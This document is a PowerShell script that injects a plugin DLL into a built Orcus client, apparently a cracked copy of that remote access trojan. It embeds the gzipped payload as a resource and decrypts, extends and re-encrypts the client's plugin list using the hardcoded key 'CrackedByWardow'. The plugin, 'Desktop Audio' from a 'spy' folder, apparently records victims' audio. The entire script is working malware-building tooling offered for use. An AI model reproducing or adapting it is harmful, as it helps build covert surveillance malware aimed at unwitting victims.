# inject_client_plugin.ps1 - embed an Orcus client command DLL into a built client.
#
#   powershell -File tools\inject_client_plugin.ps1 -ClientExe <client.exe> -OutExe <out.exe>
#
# Same format the admin builder writes (Builder.InstallPlugins): the payload
# DLL becomes an embedded resource with a GUID name, and a ResourceInfo entry
# is appended to the encrypted plugin list in Settings..cctor.
#
# Why: the builder only embeds plugins declared CommandFactory/Client, and
# FactoryCommand payloads register as factories - the command id then never
# lands in the client's command list (the tab says 'Command not found').
# Injecting with ResourceType Command fixes that without the GUI.
param(
    [Parameter(Mandatory = $true)][string]$ClientExe,
    [Parameter(Mandatory = $true)][string]$OutExe,
    [string]$PayloadDll = 'C:\Users\procat\Documents\spy\plugins\DesktopAudio\DesktopAudio.Payload.dll',
    [string]$PluginGuid = '5e8b1c2a-4f39-4b7e-9c21-8d3e6f0a2b47',
    [string]$PluginName = 'Desktop Audio',
    [string]$PluginVersion = '1.0',
    [string]$Libraries = 'C:\Users\procat\Documents\spy\administration\libraries',
    [ValidateSet('Command', 'ClientPlugin', 'FactoryCommand')][string]$ResourceType = 'Command'
)

$ErrorActionPreference = 'Stop'
Add-Type -Path (Join-Path $Libraries 'Mono.Cecil.dll')
Add-Type -Path (Join-Path $Libraries 'Orcus.Shared.dll')

$resolver = [Mono.Cecil.DefaultAssemblyResolver]::new()
$resolver.AddSearchDirectory($Libraries)
$rp = [Mono.Cecil.ReaderParameters]::new()
$rp.AssemblyResolver = $resolver
$asm = [Mono.Cecil.AssemblyDefinition]::ReadAssembly($ClientExe, $rp)

# 1. Payload as an embedded resource with a GUID name.
# The client's PluginLoader gunzips each resource - the builder stores the
# payload gzipped, so do the same here.
$resourceName = [guid]::NewGuid().ToString('N')
$raw = [IO.File]::ReadAllBytes($PayloadDll)
$compressed = New-Object IO.MemoryStream
$gzip = New-Object IO.Compression.GZipStream($compressed, [IO.Compression.CompressionMode]::Compress)
$gzip.Write($raw, 0, $raw.Length)
$gzip.Close()
$payload = $compressed.ToArray()
$resource = [Mono.Cecil.EmbeddedResource]::new($resourceName, [Mono.Cecil.ManifestResourceAttributes]::Public, $payload)
$asm.MainModule.Resources.Add($resource)
Write-Host "[+] resource $resourceName ($($raw.Length) -> $($payload.Length) gzipped bytes)"

# 2. Append the ResourceInfo to the encrypted plugin list (6th ldstr of the
#    Settings cctor, same slot the builder writes).
$settings = $asm.MainModule.Types | Where-Object { $_.FullName -eq 'Orcus.Config.Settings' }
$cctor = $settings.Methods | Where-Object { $_.Name -eq '.cctor' }
$strings = @()
foreach ($ins in $cctor.Body.Instructions) { if ($ins.OpCode.Name -eq 'ldstr') { $strings += $ins } }
if ($strings.Count -lt 6) { throw 'Settings cctor has fewer than 6 string slots' }
$slot = $strings[5]
$plain = [Orcus.Shared.Encryption.AES]::Decrypt([string]$slot.Operand, 'CrackedByWardow')
$listType = [System.Collections.Generic.List[Orcus.Shared.Plugins.ResourceInfo]]
$ser = [Orcus.Shared.NetSerializer.Serializer]::new($listType)
$deserialize = $ser.GetType().GetMethods() | Where-Object {
    $_.Name -eq 'Deserialize' -and $_.GetParameters().Count -eq 1 -and
    $_.GetParameters()[0].ParameterType -eq [byte[]]
} | Select-Object -First 1
if ($deserialize.IsGenericMethodDefinition) { $deserialize = $deserialize.MakeGenericMethod($listType) }
$list = $deserialize.Invoke($ser, @(, [Convert]::FromBase64String($plain)))

$info = [Orcus.Shared.Plugins.ResourceInfo]::new()
$info.ResourceName = $resourceName
$info.ResourceType = [Orcus.Shared.Plugins.ResourceType]::$ResourceType
$info.Guid = [guid]$PluginGuid
$info.PluginName = $PluginName
$info.PluginVersion = $PluginVersion
$list.Add($info)

$serialize = $ser.GetType().GetMethods() | Where-Object {
    $_.Name -eq 'Serialize' -and $_.GetParameters().Count -eq 1
} | Select-Object -First 1
if ($serialize.IsGenericMethodDefinition) { $serialize = $serialize.MakeGenericMethod($listType) }
$b64 = [Convert]::ToBase64String([byte[]]$serialize.Invoke($ser, @(, $list)))
$slot.Operand = [Orcus.Shared.Encryption.AES]::Encrypt($b64, 'CrackedByWardow')
Write-Host "[+] plugin list: $($list.Count) entries (added $PluginName as $ResourceType)"

# 3. Write.
$asm.Write($OutExe, [Mono.Cecil.WriterParameters]::new())
Write-Host "[+] written -> $OutExe"
